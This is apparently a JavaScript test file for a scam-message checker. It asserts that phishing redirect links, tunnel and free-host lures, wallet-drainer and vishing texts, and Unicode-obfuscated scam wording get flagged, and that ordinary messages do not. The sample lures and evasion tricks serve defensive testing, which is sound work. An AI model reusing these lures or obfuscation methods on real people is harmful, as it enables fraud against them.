  const multiQuiet = [
    'Hola mamá, nos vemos mañana para almorzar a las dos.',
    'Bonjour Marie, merci pour le dîner hier soir, à bientôt !',
    'Hallo Lukas, treffen wir uns am Freitag um 18 Uhr im Café?',
  ];
  for (const msg of multiQuiet) {
    const r = checkMessage(msg);
    assert.equal(r.matches.length, 0, 'everyday multilingual message must stay quiet: ' + msg);
  }
  console.log('PASS: multilingual scam patterns (ES/FR/DE) flagged and everyday messages quiet');
}

// Sublink redirect unwrapping, tunnel links, free-hosting phishing, and brand-in-path detection.
{
  const gWrap = link('https://www.google.com/url?q=https://paypal-verify.evil.example/login');
  assert.equal(gWrap.flagged, true, 'Google redirect wrapper should be flagged');
  assert.match(gWrap.notes.join(' '), /passes through google\.com, then sends you onward to evil\.example/);
  const msWrap = link('https://nam12.safelinks.protection.outlook.com/?url=https%3A%2F%2Fchase-reset.evil.example%2Fpay');
  assert.equal(msWrap.flagged, true, 'Outlook SafeLinks wrapper should unwrap destination');
  assert.match(msWrap.notes.join(' '), /evil\.example/);
  const freePhish = link('https://sites.google.com/view/paypal-account-verify');
  assert.equal(freePhish.flagged, true, 'free host with account/verify path should be flagged');
  assert.match(freePhish.notes.join(' '), /free website or form service/);
  const tunnel = link('https://quick-billing.trycloudflare.com/login');
  assert.equal(tunnel.flagged, true, 'temporary tunnel link should be flagged');
  const quietSite = link('https://myportfolio.pages.dev/photos');
  assert.equal(quietSite.flagged, false, 'ordinary free-host portfolio must stay quiet');
  const brandInPath = checkMessage('Please review https://sites.google.com/view/usps-redelivery-check');
  assert.ok(brandInPath.links[0].flagged && /USPS/.test(brandInPath.links[0].notes.join(' ')), 'brand impersonation in URL path should be flagged');
  assert.ok(checkMessage('Connect your wallet to claim your crypto airdrop using your 24-word recovery phrase.').matches.length >= 2, 'wallet drainer should be flagged');
  assert.ok(checkMessage('Click Allow to prove you are not a robot and continue watching.').matches.length >= 1, 'fake browser notification prompt should be flagged');
  assert.match(link('https://wa.me/15550100').notes.join(' '), /WhatsApp or Telegram/);
  const freeReply = require('../src/header-check.js').checkHeaders('From: Billing <billing@acme-corp.example>\r\nReply-To: acme.billing99@gmail.com\r\nReceived: by mail.example\r\nAuthentication-Results: spf=pass\r\n');
  assert.match(freeReply.notes.join(' '), /free webmail address/);
  const replyY = checkMessage('Please reply Y, then exit the text message and reopen to activate the link.');
  assert.ok(replyY.matches.some(m => m.id === 'activate'), 'iMessage reply-Y link activation trick should be flagged');
  const vishRenewal = checkMessage('Auto-renewal of $399.99 complete. If you did not authorize this transaction call 555-0199.');
  assert.ok(vishRenewal.matches.some(m => m.id === 'renewal'), 'fake renewal transaction vishing should be flagged');
  console.log('PASS: sublink redirect unwrapping, tunnel links, free-hosting phishing, wallet/notification/reply-Y lures, and brand-in-path checks');
}

// Adversarial obfuscation (zero-width word splitting, fullwidth/math-bold text) and defanged URL pasting.
{
  const zw = checkMessage('URGENT: Your ac\u200Bcount has been sus\u00ADpended. Buy g\u200Bift cards now.');
  assert.ok(zw.matches.some(m => m.id === 'alarm') && zw.matches.some(m => m.id === 'pay'), 'zero-width split scam words must still be caught');
  assert.ok(zw.general.some(g => /invisible/.test(g)), 'zero-width chars must still be noted');
  const fw = checkMessage('\uff35\uff32\uff27\uff25\uff2e\uff34: \uff39\uff4f\uff55\uff52 \uff41\uff43\uff43\uff4f\uff55\uff4e\uff54 \uff48\uff41\uff53 \uff42\uff45\uff45\uff4e \uff53\uff55\uff53\uff50\uff45\uff4e\uff44\uff45\uff44. \uff21\uff43\uff54 \uff4e\uff4f\uff57.');
  assert.ok(fw.matches.length >= 2, 'fullwidth Unicode scam message must still be caught');
  assert.ok(fw.general.some(g => /full-width or stylized/.test(g)), 'stylized characters must be noted');
  const mathBold = checkMessage('\ud835\udc14\ud835\udc11\ud835\udc06\ud835\udc04\ud835\udc0d\ud835\udc13: \ud835\udc18\ud835\udc28\ud835\udc2e\ud835\udc2b \ud835\udc1a\ud835\udc1c\ud835\udc1c\ud835\udc28\ud835\udc2e\ud835\udc27\ud835\udc2d \ud835\udc21\ud835\udc1a\ud835\udc2c \ud835\udc1b\ud835\udc1e\ud835\udc1e\ud835\udc27 \ud835\udc2c\ud835\udc2e\ud835\udc2c\ud835\udc29\ud835\udc1e\ud835\udc27\ud835\udc1d\ud835\udc1e\ud835\udc1d.');
  assert.ok(mathBold.matches.some(m => m.id === 'alarm'), 'mathematical bold Unicode scam message must still be caught');
  const defanged = link('hxxps://paypal[.]com[.]account-check[.]example/login');
  assert.equal(defanged.flagged, true, 'pasted defanged URL should be inspected and flagged');
  assert.equal(defanged.site, 'account-check.example', 'defanged URL should resolve real site');
  const Runner = require('../src/runner.js');
  assert.equal(Runner.detect('hxxps://paypal[.]com[.]account-check[.]example/login'), 'link', 'runner detect should treat defanged URL as link');
  const wrappedRun = Runner.run('https://www.google.com/url?q=https://evil.example/login');
  assert.ok(!(wrappedRun.blocks[0].body || '').startsWith('The website is really google.com.'), 'wrapped redirect block must not contradict itself with google.com as the real website');
  console.log('PASS: zero-width word splitting, fullwidth/math-bold evasion, and defanged URL inspection');
}

// Genuine regional and notification sites of well-known names must not be called "not a website Heed knows" (a false alarm).
{
  const runnerB = require('../src/runner.js');
  for (const t of ['Your Amazon order has shipped: https://www.amazon.fr/gp/css/order-details', 'Amazon: track it at https://www.amazon.com.au/gp/your-account/order-history',
                   'Facebook: you have a new notification https://www.facebook.com/notifications and https://fb.me/abc', 'Facebook sent you a message: https://facebookmail.com/x']) {
    const r = runnerB.run(t); const all = JSON.stringify(r);
    assert.doesNotMatch(all, /not a website Heed knows/, 'false alarm on genuine regional or notification site: ' + t);
  }
  console.log('PASS: genuine regional and notification sites of known names are not flagged');
}

// A scammer-registered amazon.<odd tld> must not pass as Amazon; only the listed real Amazon sites do.
{
  const r = require('../src/runner.js').run('Amazon: your account is locked, sign in at https://amazon.xyz/login now');
  assert.match(JSON.stringify(r), /not a website Heed knows/, 'amazon.xyz must be flagged');
  console.log('PASS: an odd amazon.* domain is still flagged');
}
